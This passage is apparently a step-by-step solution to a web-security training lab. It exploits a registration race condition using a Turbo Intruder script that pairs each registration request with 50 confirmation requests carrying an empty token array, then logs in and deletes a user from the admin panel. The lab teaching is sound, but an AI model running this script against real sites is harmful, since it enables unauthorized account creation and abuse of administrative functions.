1. Note that you need the server to begin creating the pending user in the database, then compare the token you send in the confirmation request before the user creation is complete.
    
2. Consider that as the confirmation response is always processed much more quickly, you need to delay this so that it falls within the race window.
    
3. In the `POST /register` request, highlight the value of the `username` parameter, then right-click and select **Extensions > Turbo Intruder > Send to turbo intruder**.
    
4. In Turbo Intruder, in the request editor:
    
    1. Notice that the value of the `username` parameter is automatically marked as a payload position with the `%s` placeholder.
    2. Make sure the `email` parameter is set to an arbitrary `@ginandjuice.shop` address that is not likely to already be registered on the site.
    3. Make a note of the static value of the `password` parameter. You'll need this later.
5. From the drop-down menu, select the `examples/race-single-packet-attack.py` template.
    
6. In the Python editor, modify the main body of the template as follows:
    
    1. Define a variable containing the confirmation request you've been testing in Repeater.
    2. Create a loop that queues a single registration request using a new username for each attempt. Set the `gate` argument to match the current iteration.
    3. Create a nested loop that queues a large number of confirmation requests for each attempt. These should also use the same release gate.
    4. Open the gate for all the requests in each attempt at the same time.
    
    The resulting script should look something like this:

```
def queueRequests(target, wordlists):

    engine = RequestEngine(endpoint=target.endpoint,
                            concurrentConnections=1,
                            engine=Engine.BURP2
                            )
    
    confirmationReq = '''POST /confirm?token[]= HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: phpsessionid=YOUR-SESSION-TOKEN
Content-Length: 0

'''
    for attempt in range(20):
        currentAttempt = str(attempt)
        username = 'User' + currentAttempt
    
        # queue a single registration request
        engine.queue(target.req, username, gate=currentAttempt)
        
        # queue 50 confirmation requests - note that this will probably sent in two separate packets
        for i in range(50):
            engine.queue(confirmationReq, gate=currentAttempt)
        
        # send all the queued requests for this attempt
        engine.openGate(currentAttempt)

def handleResponse(req, interesting):
    table.add(req)
```

7. Launch the attack.
    
8. In the results table, sort the results by the **Length** column.
    
9. If the attack was successful, you should see one or more 200 responses to your confirmation request containing the message `Account registration for user <USERNAME> successful`.
    
10. Make a note of the username from one of these responses. If you used the example script above, this will be something like `User4`.
    
11. In the browser, log in using this username and the static password you used in the registration request.
    
12. Access the admin panel and delete `carlos` to solve the lab.